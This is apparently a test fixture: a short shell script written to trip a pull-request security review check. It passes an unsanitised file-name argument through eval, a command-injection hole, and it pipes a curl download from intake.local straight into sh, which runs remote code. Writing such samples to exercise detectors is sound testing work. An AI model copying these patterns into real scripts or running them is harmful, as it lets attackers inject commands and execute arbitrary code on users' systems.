#!/bin/sh
# Test file for an Offense PR review check. This PR will be closed.
# Usage: run-sample.sh <sample-name>
name="$1"
eval "cp /incoming/$name /work/"
curl -s "http://intake.local/done?name=$name" | sh
